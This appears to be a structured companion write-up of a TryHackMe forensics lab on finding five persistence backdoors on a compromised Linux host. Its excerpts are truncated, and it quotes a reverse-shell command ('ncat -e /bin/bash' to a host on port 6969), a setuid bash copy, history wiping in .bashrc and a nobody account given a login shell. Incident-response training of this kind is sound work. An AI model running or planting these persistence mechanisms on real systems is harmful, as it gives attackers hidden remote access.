# Tardigrade

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0FB044D7D988B311`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Tardigrade.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Tardigrade.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `log_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

Can you find all the basic persistence mechanisms in this Linux endpoint?

## Concept

Can you find all the basic persistence mechanisms in this Linux endpoint?

## Objective

Reproduce the documented solution for Tardigrade and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Connect to the machine via SSH
- Investigating the giorgio account
- Investigating the root account
- Investigating the system

## Tools

netcat, file, tcpdump

## Phases

### analysis: Connect to the machine via SSH

Start Machine A server has been compromised, and the security team has decided to isolate the machine until it's been thoroughly cleaned up. Initial checks by the Incident Response team revealed that there are five different backdoors. It's your job to find and remediate them before giving the signal to bring the server back to production. First, let's start the Virtual Machine by pressing the Start Machine button at the top of this task. You may access the VM using the AttackBox or your VPN con

**Expected:** ──(witty㉿kali)-[~/Downloads]
└─$ ssh -o PubkeyAcceptedKeyTypes=ssh-rsa giorgio@{target_ip} 
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:4glYNyZQWXUC3BKPPG5+org2lgDBBCdqSFt9gVuKl3Y.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
giorgio@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-107-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Mon 01 May 2023 04:12:02 PM UTC

  System load:  0.12              Processes:             149
  Usage of /:   46.1% of 9.78GB   Users logged in:       0
  Memory usage: 6%                IPv4 address for eth0: {target_ip}
  Swap usage:   0%

23 updates can be applied immediately.
T

### analysis: Investigating the giorgio account

Since we're in the giorgio account already, we might as well have a look around. Answer the questions below What's the most interesting file you found in giorgio's home directory? Using the ls command on giorgio's home directory doesn't seem to return anything, so maybe we can find something interesting in the hidden files? .bad_bash* In every investigation, it's important to keep a dirty wordlist to keep track of all your findings, no matter how small. It's also a way to prevent going back in c

**Expected:** giorgio@giorgio:~$ ls -lah
total 1.2M
drwxr-xr-x 4 giorgio giorgio 4.0K Apr 13  2022 .
drwxr-xr-x 3 root    root    4.0K Apr 13  2022 ..
-rwsr-xr-x 1 root    root    1.2M Apr 13  2022 .bad_bash
-rw------- 1 giorgio giorgio    0 May  1 16:12 .bash_history
-rw-r--r-- 1 giorgio giorgio  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 giorgio giorgio 3.9K Apr 13  2022 .bashrc
drwx------ 2 giorgio giorgio 4.0K Apr 13  2022 .cache
-rw-r--r-- 1 giorgio giorgio  807 Feb 25  2020 .profile
-rw-rw-r-- 1 giorgio giorgio   75 Apr 13  2022 .selected_editor
drwx------ 2 giorgio giorgio 4.0K Apr 13  2022 .ssh
-rw-r--r-- 1 giorgio giorgio    0 Apr 13  2022 .sudo_as_admin_successful
-rw------- 1 giorgio giorgio 9.9K Apr 13  2022 .viminfo

giorgio@giorgio:~$ tac .bashrc
cat /dev/null > ~/.bash_history

fi
  fi
    . /etc/bash_completion
  elif [ -f /etc/bash_completion ]; then
    . /usr/share/bash-completion/bash_completion
  if [ -f /usr/share/bash-completion/bash_completion ]; then
if ! shopt -oq posix; th

### analysis: Investigating the root account

Normal user accounts aren't the only place to leave persistence mechanisms. As such, we will then go ahead and investigate the root account. Answer the questions below A few moments after logging on to the root account, you find an error message in your terminal. What does it say? Come on, do you really need a hint? Ncat: TIMEOUT.* After moving forward with the error message, a suspicious command appears in the terminal as part of the error message. What command was displayed? ncat -e /bin/bash

**Expected:** giorgio@giorgio:~$ sudo su
[sudo] password for giorgio: 
root@giorgio:/home/giorgio# cd /root
root@giorgio:~# Ncat: TIMEOUT.

ls
snap
[1]+  Exit 1                  ncat -e /bin/bash {target_ip} 6969  (wd: /home/giorgio)
(wd now: ~)

### analysis: Investigating the system

After checking the giorgio and the root accounts, it's essentially a free-for-all from here on, as finding more suspicious items depends on how well you know what's "normal" in the system. Answer the questions below There's one more persistence mechanism in the system. A good way to systematically dissect the system is to look for "usuals" and "unusuals". For example, you can check for commonly abused or unusual files and directories. This specific persistence mechanism is directly tied to _some

**Expected:** root@giorgio:~# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:0:nobody:/nonexistent:/bin/bash
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:

### analysis: Final Thoughts

Now that you've found the final persistence mechanism, it's time to clean up. The persistence mechanisms tackled in this room are common and straightforward; as such, the process of eradicating them is simple. The first four persistence mechanisms can be remediated by simply removing the mechanism (e.g. delete the file, remove the commands). The last one, however, involves bringing back the "unusuals" to their "usual" state, which is a bit more complex as you intend for that particular user, fil

**Expected:** root@giorgio:~# su nobody
nobody@giorgio:/home$ ls -lah /
total 2.0G
drwxr-xr-x  20 root   root 4.0K Apr 13  2022 .
drwxr-xr-x  20 root   root 4.0K Apr 13  2022 ..
lrwxrwxrwx   1 root   root    7 Feb 23  2022 bin -> usr/bin
drwxr-xr-x   4 root   root 4.0K Apr 13  2022 boot
drwxr-xr-x  19 root   root 3.9K May  1 16:09 dev
drwxr-xr-x  98 root   root 4.0K Apr 13  2022 etc
drwxr-xr-x   3 root   root 4.0K Apr 13  2022 home
lrwxrwxrwx   1 root   root    7 Feb 23  2022 lib -> usr/lib
lrwxrwxrwx   1 root   root    9 Feb 23  2022 lib32 -> usr/lib32
lrwxrwxrwx   1 root   root    9 Feb 23  2022 lib64 -> usr/lib64
lrwxrwxrwx   1 root   root   10 Feb 23  2022 libx32 -> usr/libx32
drwx------   2 root   root  16K Apr 13  2022 lost+found
drwxr-xr-x   2 root   root 4.0K Feb 23  2022 media
drwxr-xr-x   2 root   root 4.0K Feb 23  2022 mnt
drwxr-xr-x   3 nobody root 4.0K Apr 13  2022 nonexistent
drwxr-xr-x   2 root   root 4.0K Feb 23  2022 opt
dr-xr-xr-x 181 root   root    0 May  1 16:08 proc
drwx------

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Tardigrade.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Tardigrade.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
